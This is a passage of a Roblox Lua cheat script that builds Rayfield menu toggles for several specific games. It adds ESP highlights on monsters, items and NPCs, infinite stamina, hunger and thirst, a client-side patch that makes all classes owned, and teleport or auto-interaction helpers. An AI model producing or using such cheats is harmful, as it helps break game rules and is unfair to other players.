    Tab:CreateToggle({
        Name = "unlock lounge",
        CurrentValue = false,
        Flag = "asdadsa",
        Callback = function(Value)
            if Value then
                lounge:Destroy()
            end
        end,
    })
end

if game.PlaceId == 86277251633288 then


end

--el silbon
if game.PlaceId == 110630095733829 then
    _G.NotGames2 = false

    local Tab = Window:CreateTab("Visuals", 4483362458)
    local player = Players.LocalPlayer

    -- =====================================================
    -- FOOD ESP
    -- =====================================================

    local foodFolder = workspace:WaitForChild("FoodItems")
    local foodESPEnabled = false
    local foodConnections = {}

    local function addFoodESP(object)
        if not foodESPEnabled or not object:IsA("Model") and not object:IsA("BasePart") then
            return
        end

        if object:FindFirstChild("dildough") then
            return
        end

        local esp = Instance.new("Highlight")
        esp.Name = "dildough"
        esp.Adornee = object
        esp.Parent = object
    end

    local function clearFoodESP()
        for _, object in ipairs(foodFolder:GetChildren()) do
            local esp = object:FindFirstChild("dildough")
            if esp then
                esp:Destroy()
            end
        end
    end

    Tab:CreateToggle({
        Name = "food esp",
        CurrentValue = false,
        Flag = "ElSilbonFoodESP",
        Callback = function(Value)
            foodESPEnabled = Value

            if foodConnections.added then
                foodConnections.added:Disconnect()
                foodConnections.added = nil
            end

            if Value then
                for _, object in ipairs(foodFolder:GetChildren()) do
                    addFoodESP(object)
                end

                foodConnections.added = foodFolder.ChildAdded:Connect(function(object)
                    task.defer(addFoodESP, object)
                end)
            else
                clearFoodESP()
            end
        end,
    })

    -- =====================================================
    -- SILBON ESP
    -- =====================================================

    local silbonesFolder = workspace:WaitForChild("Silbones")
    local silbonESPEnabled = false
    local silbonConnections = {}

    local function addSilbonESP(object)
        if not silbonESPEnabled or not object:IsA("Model") and not object:IsA("BasePart") then
            return
        end

        if object:FindFirstChild("silbonnna") then
            return
        end

        local esp = Instance.new("Highlight")
        esp.Name = "silbonnna"
        esp.Adornee = object
        esp.Parent = object
    end

    local function clearSilbonESP()
        for _, object in ipairs(silbonesFolder:GetChildren()) do
            local esp = object:FindFirstChild("silbonnna")
            if esp then
                esp:Destroy()
            end
        end
    end

    Tab:CreateToggle({
        Name = "silbonnna esp",
        CurrentValue = false,
        Flag = "ElSilbonMonsterESP",
        Callback = function(Value)
            silbonESPEnabled = Value

            if silbonConnections.added then
                silbonConnections.added:Disconnect()
                silbonConnections.added = nil
            end

            if Value then
                for _, object in ipairs(silbonesFolder:GetChildren()) do
                    addSilbonESP(object)
                end

                silbonConnections.added = silbonesFolder.ChildAdded:Connect(function(object)
                    task.defer(addSilbonESP, object)
                end)
            else
                clearSilbonESP()
            end
        end,
    })

    -- =====================================================
    -- INFINITE STAMINA / THIRST / HUNGER
    -- =====================================================

    local overrideEnabled = false
    local attributeConnections = {}
    local overriding = false
    local attributes = {"Stamina", "Thirst", "Hunger"}

    local function disconnectAttributeConnections()
        for _, connection in ipairs(attributeConnections) do
            if connection.Connected then
                connection:Disconnect()
            end
        end
        table.clear(attributeConnections)
    end

    local function setupCharacter(character)
        disconnectAttributeConnections()

        if not overrideEnabled or not character then
            return
        end

        local function apply()
            if overriding or not overrideEnabled or not character.Parent then
                return
            end

            overriding = true
            for _, attribute in ipairs(attributes) do
                if character:GetAttribute(attribute) ~= 100 then
                    character:SetAttribute(attribute, 100)
                end
            end
            overriding = false
        end

        apply()

        for _, attribute in ipairs(attributes) do
            table.insert(
                attributeConnections,
                character:GetAttributeChangedSignal(attribute):Connect(apply)
            )
        end
    end

    local characterConnection = player.CharacterAdded:Connect(function(character)
        setupCharacter(character)
    end)

    Tab:CreateToggle({
        Name = "Infinite Stamina / Hunger / Thirst",
        CurrentValue = false,
        Flag = "ElSilbonInfiniteStats",
        Callback = function(value)
            overrideEnabled = value

            if value then
                if player.Character then
                    setupCharacter(player.Character)
                end
            else
                disconnectAttributeConnections()
            end
        end,
    })
end

--el sibon lobby
if game.PlaceId == 73632514185270 then
    local Tab = Window:CreateTab("Visuals", 4483362458)
    _G.NotGames2 = false
    Tab:CreateToggle({
        Name = "client own all class",
        CurrentValue = false,
        Flag = "tsgameguennilylorelowkkirdkhasnoanticheat",
        Callback = function(Value)
            local Classes = require(game:GetService("ReplicatedStorage").Classes)

            if not Classes.__ownsPatched then
                Classes.__ownsPatched = true
                Classes.owns = function()
                    return true
                end
            end
        end,
    })

end

if game.PlaceId == 112687920950453 then
    _G.NotGames2 = false

    local tab = Window:CreateTab("namub", 4483362458)
    local Players = game:GetService("Players")
    local lplr = Players.LocalPlayer

    local fam = workspace:WaitForChild("Family")
    local furnish = workspace:WaitForChild("House"):WaitForChild("Furnishing")

    local autoSleep = false
    local familyESP = false

    local stateConnection
    local familyHighlight

    -- FAMILY
    local function getfam()
        return fam:GetChildren()[1]
    end

    -- FIND BED
    local function findbed()
        for _, v in ipairs(furnish:GetDescendants()) do
            if v:IsA("ProximityPrompt") and v.Enabled then
                return v
            end
        end
    end

    -- AUTO SLEEP
    local function gotobed()
        if not autoSleep then return end

        local character = lplr.Character
        local hrp = character and character:FindFirstChild("HumanoidRootPart")
        if not hrp then return end

        local bed = findbed()
        if not bed then return end

        local part = bed.Parent

        if part:IsA("Attachment") then
            part = part.Parent
        end

        if not part or not part:IsA("BasePart") then return end

        hrp.CFrame = part.CFrame
        bed.HoldDuration = 0
        bed.MaxActivationDistance = math.huge

        if typeof(fireProximityPrompt) == "function" then
            fireProximityPrompt(bed)
        end
    end

    local function checkState()
        if not autoSleep then return end

        local family = getfam()
        if not family then return end

        local state = family:GetAttribute("State")

        if state == "Investigate" or state == "Check" then
            gotobed()
        end
    end

    local function setAutoSleep(value)
        autoSleep = value

        if stateConnection then
            stateConnection:Disconnect()
            stateConnection = nil
        end

        if autoSleep then
            local family = getfam()

            if family then
                stateConnection =
                    family:GetAttributeChangedSignal("State"):Connect(checkState)
            end

            checkState()
        end
    end

    -- FAMILY ESP
    local function setFamilyESP(value)
        familyESP = value

        if familyHighlight then
            familyHighlight:Destroy()
            familyHighlight = nil
        end

        if familyESP then
            local family = getfam()

            if family then
                familyHighlight = Instance.new("Highlight")
                familyHighlight.Name = "FamilyESP"
                familyHighlight.FillColor = Color3.fromRGB(255, 0, 0)
                familyHighlight.OutlineColor = Color3.fromRGB(255, 255, 255)
                familyHighlight.Parent = family
            end
        end
    end

    -- RAYFIELD TOGGLES
    tab:CreateToggle({
        Name = "Auto Sleep",
        CurrentValue = false,
        Flag = "AutoSleep",
        Callback = function(value)
            setAutoSleep(value)
        end,
    })

    tab:CreateToggle({
        Name = "Family ESP",
        CurrentValue = false,
        Flag = "FamilyESP",
        Callback = function(value)
            setFamilyESP(value)
        end,
    })

    -- TELEPORT BUTTON
    tab:CreateButton({
        Name = "TP to Family Car",
        Callback = function()
            local character = Players.LocalPlayer.Character
            local hrp = character and character:FindFirstChild("HumanoidRootPart")

            local yard = workspace:FindFirstChild("Yard")
            local car = yard and yard:FindFirstChild("FamilyCar")

            if hrp and car then
                if car:IsA("Model") then
                    hrp.CFrame = car:GetPivot() + Vector3.new(0, 3, 0)
                elseif car:IsA("BasePart") then
                    hrp.CFrame = car.CFrame + Vector3.new(0, 3, 0)
                end
            end
        end,
    })
end

--mouse cha 2
if game.PlaceId == 89146715246556 then
            _G.NotGames2 = false
    local tab = Window:CreateTab("maibn", 4483362458)

    tab:CreateButton({
        Name = "mouses esp ha",
        Callback = function()
            for i, v in pairs(workspace:GetChildren()) do
                if v.Name:find("Visual") then
                    local esp = Instance.new("Highlight")
                    esp.Adornee = v
                    esp.Parent = v
                end
            end
        end,
    })

    tab:CreateButton({
        Name = "collectable esp",
        Callback = function()
            for i, v in pairs(workspace:GetDescendants()) do
                if v:IsA("ProximityPrompt") then
                    local parent = v.Parent

                    if parent and parent:IsA("Model") then
                        local esp = Instance.new("Highlight")
                        esp.Adornee = parent
                        esp.Parent = parent
                    end
                end
            end
        end,
    })
end